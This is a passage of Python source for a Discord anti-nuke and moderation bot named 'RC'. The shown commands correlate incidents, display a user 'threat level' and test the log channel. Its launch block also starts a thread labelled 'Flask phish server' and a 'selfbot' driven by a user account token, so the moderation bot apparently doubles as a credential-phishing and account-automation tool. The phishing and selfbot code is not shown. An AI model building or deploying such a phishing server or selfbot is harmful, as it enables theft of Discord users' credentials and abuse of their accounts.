            timestamp=discord.utils.utcnow()
        )
        for g in groups[:8]:
            ts_str   = f"<t:{int(g['last_ts'])}:R>"
            actions  = ", ".join(a.replace("_"," ") for a in g["actions"])
            embed.add_field(
                name=f"[{g['severity']}] {g['actor_str']} — {g['count']} event(s)",
                value=f"Actions: {actions}\nLast: {ts_str}",
                inline=False
            )
        embed.set_footer(text=f"Events correlated within {CORRELATION_WINDOW}s windows | Showing newest first")
        await ctx.send(embed=embed, delete_after=90)

    # ── INTEL ─────────────────────────────────────────────────
    elif action == "intel":
        if not ctx.message.mentions:
            await ctx.send("❌ Usage: `!RC intel @user`", delete_after=5); return
        target = ctx.message.mentions[0]
        incidents = sentinel_incidents.get(guild.id, [])
        actor_events = [i for i in incidents if i.get("actor") == target.id]
        recent = [i for i in actor_events if time.time() - i["ts"] < 86400]
        all_actions = [i["action"] for i in actor_events]
        action_counts = {}
        for a in all_actions:
            action_counts[a] = action_counts.get(a, 0) + 1
        threat = "🔴 HIGH" if len(recent) >= 3 else ("🟡 MEDIUM" if recent else "🟢 LOW")
        embed = discord.Embed(
            title=f"🔎 Intel — {target}",
            color=0xff0000 if "HIGH" in threat else (0xff9900 if "MEDIUM" in threat else 0x00ff00),
            timestamp=discord.utils.utcnow()
        )
        embed.set_thumbnail(url=target.display_avatar.url)
        embed.add_field(name="Threat Level",    value=threat,                        inline=True)
        embed.add_field(name="Total Incidents", value=str(len(actor_events)),        inline=True)
        embed.add_field(name="Last 24h",        value=str(len(recent)),              inline=True)
        embed.add_field(name="Whitelisted",
                        value="Yes ✅" if target.id in antinuke_whitelist.get(guild.id, set()) else "No ❌",
                        inline=True)
        embed.add_field(name="Joined",
                        value=target.joined_at.strftime("%Y-%m-%d") if target.joined_at else "?",
                        inline=True)
        if action_counts:
            top = sorted(action_counts.items(), key=lambda x: x[1], reverse=True)[:5]
            embed.add_field(
                name="Top Actions",
                value="\n".join(f"`{a.replace('_',' ')}` × {n}" for a,n in top),
                inline=False
            )
        if recent:
            last = recent[-1]
            embed.add_field(name="Last Incident",
                            value=f"`{last['action']}` — <t:{int(last['ts'])}:R>", inline=False)
        embed.set_footer(text="RC — Security Intelligence")
        await ctx.send(embed=embed, delete_after=60)

    # ── LOGTEST ───────────────────────────────────────────────
    elif action == "logtest":
        embed = discord.Embed(
            title="🧪 RC — Log Channel Test",
            description="If you can see this in the log channel, logging is working correctly.",
            color=0x00ff00,
            timestamp=discord.utils.utcnow()
        )
        embed.add_field(name="Triggered by", value=str(ctx.author), inline=True)
        await log_antinuke_event(guild, embed)
        await ctx.send("✅ Test log sent.", delete_after=5)

    else:
        await ctx.send(
            f"❌ Unknown action `{action}`. Use `!RC help` for the full command list.",
            delete_after=8
        )

# ══════════════════════════════════════════════════════════════
#  SETUP HOOK
# ══════════════════════════════════════════════════════════════

async def setup_hook():
    bot.add_view(VerifyButton())
    bot.add_view(HelpView())

bot.setup_hook = setup_hook


# ─────────────────────────────────────────────────────────────
#  LAUNCH — flask thread → selfbot thread → external bot → main bot
# ─────────────────────────────────────────────────────────────

if __name__ == "__main__":
    # 1. Flask phish server
    t_flask = threading.Thread(target=_run_flask, daemon=True)
    t_flask.start()
    print("[MAIN] Flask started on port 8080")

    # 2. Selfbot (only if SELF_TOKEN is set)
    if SELF_TOKEN and SELF_TOKEN != "YOUR_USER_TOKEN_HERE":
        t_selfbot = threading.Thread(target=_run_selfbot, daemon=True)
        t_selfbot.start()
        print("[MAIN] Selfbot thread started")
    else:
        print("[MAIN] SELF_TOKEN not set — selfbot skipped")

    # 3. External bot / slash-command bot (bot.py — only if BOT_TOKEN is set)
    if os.environ.get("BOT_TOKEN"):
        t_extbot = threading.Thread(target=_run_external_bot, daemon=True)
        t_extbot.start()
        print("[MAIN] External bot thread started")
    else:
        print("[MAIN] BOT_TOKEN not set — external bot skipped")

    # 4. Main bot (takes the main thread / event loop)
    print("[MAIN] Starting main bot...")
    bot.run(TOKEN)
